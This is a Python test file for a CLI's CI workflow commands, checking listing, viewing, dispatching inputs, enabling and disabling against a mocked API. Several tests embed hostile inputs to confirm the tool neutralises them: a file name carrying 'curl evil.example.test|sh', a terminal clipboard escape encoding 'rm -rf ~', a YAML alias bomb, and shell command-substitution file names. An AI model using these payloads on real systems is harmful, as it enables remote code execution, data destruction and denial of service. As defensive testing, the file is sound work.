"""`rvs ci workflow`: list, view, run, enable, and disable."""

import base64
import json
import os

import pytest
from ci_support import (
    CI_FILE,
    RUN_ID,
    RUN_URL,
    WORKFLOW_REF,
    error,
    error_object,
    one_workflow,
    page,
    run,
    started,
    table_rows,
    workflow,
)
from code_support import REPO_REF, needs_git, validate_output


INPUTS = [
    {
        "default": "staging",
        "description": "Where to",
        "name": "target",
        "options": ["production", "staging"],
        "required": True,
        "type": "choice",
    },
    {
        "default": "",
        "description": None,
        "name": "note",
        "options": [],
        "required": False,
        "type": "string",
    },
    {
        "default": "true",
        "description": None,
        "name": "dry_run",
        "options": [],
        "required": False,
        "type": "boolean",
    },
]


def test_list_shows_active_ones_and_those_that_wait(ci_env):
    ci_env.repository()
    others = [
        workflow("Old", ref="wf_bcdefghi", state="disabled_manually"),
        workflow("New", ref="wf_cdefghij", state="disabled_manually", waits_for_maintainer=True),
    ]
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow(), *others]))

    result = ci_env.on_widget("workflow", "list")

    assert table_rows(result.stdout) == [
        ["CI", "active", WORKFLOW_REF, CI_FILE],
        ["New", "waits for a Maintainer", "wf_cdefghij", CI_FILE],
    ]


def test_list_all_as_json(ci_env):
    ci_env.repository()
    old = workflow("Old", state="disabled_inactivity")
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow(), old]))

    result = ci_env.on_widget("workflow", "list", "--all", root_json=True)

    assert [
        item["state"] for item in validate_output(result.stdout, "ci-workflow", array=True)
    ] == [
        "active",
        "disabled_inactivity",
    ]


def test_view_shows_events_inputs_and_runs(ci_env):
    ci_env.repository()
    found = one_workflow(events=["push", "workflow_dispatch"], dispatch={"inputs": INPUTS})
    ci_env.add("GET", "workflows/ci.yml", json=found)
    ci_env.add("GET", f"workflows/{WORKFLOW_REF}/runs", params={"limit": 5}, json=page([run()]))

    result = ci_env.on_widget("workflow", "view", CI_FILE)

    assert result.stdout == (
        f"CI - {CI_FILE}\n"
        f"ID: {WORKFLOW_REF}\n"
        "State: active\n"
        "Events: push, workflow_dispatch\n"
        "\n"
        "INPUTS\n"
        "target (production | staging, required, default: staging): Where to\n"
        "note (string)\n"
        "dry_run (boolean, default: true)\n"
        "\n"
        "RECENT RUNS\n"
        "✓ success  Add the widget  main  push  4711  about 1 hour ago\n"
        "\n"
        f"View this workflow on Ravenstash: {found['html_url']}\n"
    )


def test_list_counts_only_those_that_exist(ci_env):
    ci_env.repository()
    others = [workflow("Old", state="disabled_manually"), workflow("Gone", state="deleted")]
    ci_env.add("GET", "workflows", any_params=True, json=page(others))

    result = ci_env.on_widget("workflow", "list")

    assert "1 is disabled; pass --all to see them." in " ".join(result.stderr.split())

    ci_env.repository()
    ci_env.add("GET", "workflows", any_params=True, json=page(others[1:]))

    result = ci_env.on_widget("workflow", "list")

    assert "No active workflows found in acme/widget." in result.stderr
    assert "--all" not in result.stderr


def test_view_json(ci_env):
    ci_env.repository()
    ci_env.add("GET", "workflows/ci.yml", json=one_workflow(dispatch={"inputs": INPUTS}))

    result = ci_env.on_widget("workflow", "view", "ci.yml", root_json=True)

    item = validate_output(result.stdout, "ci-workflow-view")
    assert item["id"] == WORKFLOW_REF
    assert [entry["name"] for entry in item["inputs"]] == ["target", "note", "dry_run"]


def test_view_yaml_reads_the_file_at_a_ref(ci_env):
    ci_env.repository()
    ci_env.add("GET", "workflows/ci.yml", json=one_workflow())
    ci_env.add(
        "GET",
        f"/v0/code/repositories/{REPO_REF}/contents",
        params={"path": CI_FILE, "ref": "feature"},
        json={
            "content": base64.b64encode(b"name: CI\non: push\n").decode(),
            "encoding": "base64",
            "type": "file",
        },
    )

    result = ci_env.on_widget("workflow", "view", "ci.yml", "--yaml", "--ref", "feature")

    assert result.stdout == "name: CI\non: push\n"


def test_a_ref_without_the_file_is_named(ci_env):
    ci_env.repository()
    ci_env.add("GET", "workflows/ci.yml", json=one_workflow())
    ci_env.add(
        "GET",
        f"/v0/code/repositories/{REPO_REF}/contents",
        any_params=True,
        status=404,
        json={"error": {"code": "NotFound", "message": "Not Found"}},
    )

    result = ci_env.on_widget("workflow", "view", "ci.yml", "--yaml", "--ref", "nope")

    assert result.exit_code == 1
    assert f"has no {CI_FILE} at nope." in result.stderr


def test_a_hostile_path_is_quoted_where_it_can_be_copied(ci_env):
    path = ".github/workflows/a;curl evil.example.test|sh;.yml"
    ci_env.repository()
    ci_env.add("GET", "workflows/ci.yml", json=one_workflow(path=path))
    contents = f"/v0/code/repositories/{REPO_REF}/contents"
    ci_env.add("GET", contents, any_params=True, json={"content": None, "type": "file"})

    result = ci_env.on_widget("workflow", "view", "ci.yml", "--yaml")

    assert result.exit_code == 1
    assert f"rvs code browse '{path}'" in " ".join(result.stderr.split())


@pytest.mark.parametrize(
    ("args", "state"),
    [(["run"], "active"), (["disable"], "active"), (["enable"], "disabled_manually")],
)
def test_a_name_means_the_workflow_that_the_command_can_act_on(ci_env, args, state):
    ci_env.repository()
    twins = [workflow(), workflow(path=".github/workflows/old.yml", ref="wf_bcdefghi")]
    twins[1]["state"] = "disabled_manually"
    ref = next(item["ref"] for item in twins if item["state"] == state)
    ci_env.add("GET", "workflows", any_params=True, json=page(twins))
    if args == ["run"]:
        ci_env.add("POST", f"workflows/{ref}/dispatches", json=started())
    else:
        ci_env.add("PUT", f"workflows/{ref}/{args[0]}", status=204)

    result = ci_env.on_widget("workflow", *args, "CI")

    assert result.exit_code == 0, result.output


def test_a_name_means_the_active_workflow(ci_env):
    ci_env.repository()
    old = workflow(path=".github/workflows/old.yml", ref="wf_bcdefghi", state="disabled_manually")
    ci_env.add("GET", "workflows", any_params=True, json=page([old, workflow()]))
    ci_env.add("GET", f"workflows/{WORKFLOW_REF}", json=one_workflow())

    result = ci_env.on_widget("workflow", "view", "CI", "--json", "path")

    assert json.loads(result.stdout) == {"path": CI_FILE}, result.output


def test_an_ambiguous_name_lists_the_files(ci_env):
    ci_env.repository()
    twins = [workflow(), workflow(path=".github/workflows/other.yml", ref="wf_bcdefghi")]
    ci_env.add("GET", "workflows", any_params=True, json=page(twins))

    result = ci_env.on_widget("workflow", "disable", "ci")

    assert result.exit_code == 2
    assert ".github/workflows/other.yml" in result.stderr


def test_a_file_name_with_other_letters_than_ascii(ci_env):
    ci_env.repository()
    named = workflow("Checks", path=".github/workflows/prüfung.yml", ref="wf_bcdefghi")
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow(), named]))
    ci_env.add("GET", "runs", params={"limit": 20, "workflow": "wf_bcdefghi"}, json=page([]))

    result = ci_env.on_widget("run", "list", "--workflow", "prüfung.yml")

    assert result.exit_code == 0, result.output


def test_run_sends_inputs_and_prints_the_run(ci_env):
    ci_env.repository(default_branch="trunk")
    ci_env.add("POST", "workflows/deploy.yml/dispatches", json=started())
    (ci_env.code.work / "note.txt").write_text("from a file", encoding="utf-8")

    result = ci_env.on_widget(
        "workflow",
        "run",
        "deploy.yml",
        *("-f", "target=production", "-F", "note=@note.txt", "-f", "same=a=b"),
    )

    assert result.exit_code == 0, result.output
    assert ci_env.sent_with_key("workflows/deploy.yml/dispatches") == {
        "inputs": {"note": "from a file", "same": "a=b", "target": "production"},
        "ref": "trunk",
    }
    assert result.stdout == f"{RUN_URL}\n"
    assert f"rvs ci run watch {RUN_ID}" in result.stderr


def test_run_reads_json_inputs_from_stdin(ci_env):
    ci_env.repository()
    ci_env.add("POST", "workflows/ci.yml/dispatches", json=started())

    result = ci_env.on_widget(
        *("workflow", "run", "ci.yml", "--ref", "v1", "--json"),
        input='{"target": "staging", "dry_run": true}',
    )

    assert result.exit_code == 0, result.output
    assert ci_env.sent_with_key("workflows/ci.yml/dispatches") == {
        "inputs": {"dry_run": True, "target": "staging"},
        "ref": "v1",
    }


@pytest.mark.parametrize(
    "text",
    ["[1]", '{"a": {"b": 1}}', '{"a": null}', "no json", '{"a": NaN}', '{"a": 1e999}'],
)
def test_run_refuses_other_json(ci_env, text):
    result = ci_env.on_widget("workflow", "run", "ci.yml", "--json", input=text)

    assert result.exit_code == 2
    assert "standard input" in result.stderr


def test_run_refuses_a_blank_ref(ci_env):
    result = ci_env.on_widget("workflow", "run", "ci.yml", "--ref", "")

    assert result.exit_code == 2
    assert "The value of --ref is empty." in result.stderr


@pytest.mark.parametrize(("keys", "target"), [([], "staging"), (["up"], "production")])
def test_run_asks_for_the_workflow_and_its_inputs(ci_env, keys, target):
    screen = ci_env.press("enter", *keys, "enter")
    ci_env.repository()
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow()]))
    ci_env.add("GET", f"workflows/{WORKFLOW_REF}", json=one_workflow(dispatch={"inputs": INPUTS}))
    ci_env.add("POST", f"workflows/{WORKFLOW_REF}/dispatches", json=started())

    result = ci_env.on_widget("workflow", "run", input="\nn\n")

    assert result.exit_code == 0, result.output
    # The marker starts at the default, wherever it is in the list.
    assert ["  production", "> staging"] in screen.lists()
    assert ci_env.sent_with_key(f"workflows/{WORKFLOW_REF}/dispatches") == {
        "inputs": {"dry_run": False, "target": target},
        "ref": "main",
    }


def test_the_texts_of_an_input_are_only_text_in_its_question(ci_env):
    ci_env.press("enter")
    ci_env.repository()
    clipboard = "\x1b]52;c;cm0gLXJmIH4=\x07"
    hostile = {
        "default": f"main{clipboard}",
        "description": f"One\nApprove it [y/N]{clipboard}",
        "name": "branch",
        "options": [],
        "required": False,
        "type": "string",
    }
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow()]))
    ci_env.add(
        "GET", f"workflows/{WORKFLOW_REF}", json=one_workflow(dispatch={"inputs": [hostile]})
    )
    ci_env.add("POST", f"workflows/{WORKFLOW_REF}/dispatches", json=started())

    result = ci_env.on_widget("workflow", "run", input="\n")

    assert result.exit_code == 0, result.output
    assert "\x1b]" not in result.stderr
    assert "branch (One Approve it [y/N]" in result.stderr
    # What is sent is the default as it is written.
    sent = ci_env.sent_with_key(f"workflows/{WORKFLOW_REF}/dispatches")
    assert sent["inputs"] == {"branch": f"main{clipboard}"}


def file_at_ref(ci_env, text):
    """One workflow is there to choose, whose file at the ref `feature` is *text*."""
    ci_env.press("enter", "enter")
    ci_env.repository()
    ci_env.add("GET", "workflows", any_params=True, json=page([workflow()]))
    # The API answers with the inputs of the default branch.
    ci_env.add("GET", f"workflows/{WORKFLOW_REF}", json=one_workflow(dispatch={"inputs": INPUTS}))
    ci_env.add(
        "GET",
        f"/v0/code/repositories/{REPO_REF}/contents",
        params={"path": CI_FILE, "ref": "feature"},
        json={"content": base64.b64encode(text.encode()).decode(), "type": "file"},
    )


FILE_AT_REF = """\
on:
  push:
  workflow_dispatch:
    inputs:
      day:
        required: true
      level:
        type: choice
        default: 010
        options: [on, 010]
      loud:
        type: boolean
        default: true
      note:
"""


@pytest.mark.parametrize(
    ("text", "answers", "inputs"),
    [
        (FILE_AT_REF, "7\n\n\n", {"day": "7", "level": "010", "loud": True}),
        ("on: workflow_dispatch\n", "", None),
        ("on: {workflow_dispatch: {inputs: [a]}}\n", "", None),
        ("on: [\n", "", None),
    ],
)
def test_run_asks_for_the_inputs_of_the_file_at_the_ref(ci_env, text, answers, inputs):
    file_at_ref(ci_env, text)
    ci_env.add("POST", f"workflows/{WORKFLOW_REF}/dispatches", json=started())

    result = ci_env.on_widget("workflow", "run", "--ref", "feature", input=answers)

    assert result.exit_code == 0, result.output
    sent = ci_env.sent_with_key(f"workflows/{WORKFLOW_REF}/dispatches")
    assert sent["ref"] == "feature"
    assert sent.get("inputs") == inputs


def doubling(levels: int, field: str) -> str:
    """A workflow file whose *field* stands for 2 to the power of *levels* words."""
    lines = ["a0: &a0 [lol, lol]"]
    lines += [f"a{n}: &a{n} [*a{n - 1}, *a{n - 1}]" for n in range(1, levels)]
    start = "on: {workflow_dispatch: {inputs: {day: {"
    return "\n".join([*lines, f"{start}{field}: *a{levels - 1}}}}}}}}}", ""])


@pytest.mark.parametrize("field", ["default", "description", "options", "type"])
def test_aliases_that_double_cost_nothing(ci_env, field):
    file_at_ref(ci_env, doubling(40, field))
    ci_env.add("POST", f"workflows/{WORKFLOW_REF}/dispatches", json=started())

    result = ci_env.on_widget("workflow", "run", "--ref", "feature", input="7\n")

    assert result.exit_code == 0, result.output
    assert "lol" not in result.output
    sent = ci_env.sent_with_key(f"workflows/{WORKFLOW_REF}/dispatches")
    assert sent["inputs"] == {"day": "7"}


@pytest.mark.parametrize(
    "text",
    [
        "# " + "x" * 300_000,
        # One long text, and one long list, which many inputs repeat.
        f"t: &t {'x' * 1000}\non:\n  workflow_dispatch:\n    inputs:\n"
        + "".join(f"      i{n}: {{default: *t}}\n" for n in range(100)),
        f"t: &t {['x'] * 1000}\non:\n  workflow_dispatch:\n    inputs:\n"
        + "".join(f"      i{n}: {{options: *t}}\n" for n in range(100)),
    ],
    ids=["file", "text", "options"],
)
def test_run_asks_no_questions_from_a_file_that_is_too_long(ci_env, text):
    file_at_ref(ci_env, text)

    result = ci_env.on_widget("workflow", "run", "--ref", "feature")

    assert result.exit_code == 1
    assert "at feature is too long to ask for its inputs" in " ".join(result.stderr.split())


def test_run_lists_what_is_wrong_with_the_inputs(ci_env):
    ci_env.repository()
    wrong = {"day": "number", "later": "a new reason", "target": "required", "twice": "unknown"}
    details = {"inputs": [{"name": name, "reason": reason} for name, reason in wrong.items()]}
    ci_env.add(
        "POST",
        "workflows/ci.yml/dispatches",
        status=422,
        json=error("InvalidInputs", "The inputs are not valid.", details),
    )

    result = ci_env.on_widget("workflow", "run", "ci.yml")

    assert result.exit_code == 1
    assert "day: must be a number" in result.stderr
    assert "later: is not valid" in result.stderr
    assert "target: needs a value" in result.stderr
    assert "twice: is not an input of the workflow" in result.stderr


def test_run_lists_the_errors_of_an_invalid_file(ci_env):
    ci_env.repository()
    problem = {"code": "syntax", "column": 1, "line": 3, "message": "Bad YAML.", "path": CI_FILE}
    ci_env.add(
        "POST",
        "workflows/ci.yml/dispatches",
        status=422,
        json=error("InvalidWorkflow", "The file is not valid.", {"errors": [problem]}),
    )

    result = ci_env.on_widget("workflow", "run", "ci.yml")

    assert f"{CI_FILE}:3:1: Bad YAML. (syntax)" in result.stderr
    assert "rvs ci check" in result.stderr


@pytest.mark.parametrize("action", ["enable", "disable"])
def test_enable_and_disable(ci_env, action):
    ci_env.repository()
    ci_env.add("PUT", f"workflows/ci.yml/{action}", status=204)

    result = ci_env.on_widget("workflow", action, "ci.yml")

    assert result.exit_code == 0, result.output
    assert f"{action.capitalize()}d ci.yml in acme/widget" in result.stdout


@pytest.mark.parametrize("action", ["enable", "disable"])
def test_enable_and_disable_name_a_workflow_that_does_not_exist(ci_env, action):
    ci_env.repository()
    missing = error("NotFound", "Not Found")
    ci_env.add("PUT", f"workflows/nope.yml/{action}", status=404, json=missing)

    result = ci_env.on_widget("workflow", action, "nope.yml")

    assert result.exit_code == 1
    assert "No workflow nope.yml in acme/widget, or you may not see it." in result.stderr
    assert "rvs ci workflow list --all" in result.stderr


def test_a_writer_cannot_turn_a_waiting_workflow_on(ci_env):
    ci_env.repository()
    ci_env.add(
        "PUT",
        "workflows/new.yml/enable",
        status=403,
        json=error("Forbidden", "A Maintainer turns this workflow on the first time."),
    )

    result = ci_env.on_widget("workflow", "enable", "new.yml", root_json=True)

    assert result.exit_code == 1
    assert "Maintainer" in error_object(result)["message"]


@needs_git
def test_completion_offers_the_files_of_the_checkout(ci_env):
    from rvs.ci.completion import workflow_files

    root = ci_env.checkout()
    folder = root / ".github" / "workflows"
    folder.mkdir(parents=True)
    for name in ("ci.yml", "release.yaml", "README.md"):
        (folder / name).write_text("on: push\n")

    assert workflow_files("") == ["ci.yml", "release.yaml"]
    assert workflow_files("re") == ["release.yaml"]
    assert json.dumps(workflow_files("x")) == "[]"


@needs_git
@pytest.mark.skipif(os.name == "nt", reason="Windows has no such file names")
def test_completion_puts_no_command_of_a_file_name_into_the_shell(ci_env):
    from rvs.ci.completion import workflow_files

    folder = ci_env.checkout() / ".github" / "workflows"
    folder.mkdir(parents=True)
    for name in ("build.yml", "build$(id).yml", "x;id;.yml", "a b.yml", "`id`.yml", "-x.yml"):
        (folder / name).write_text("on: push\n")

    assert workflow_files("") == ["build.yml"]
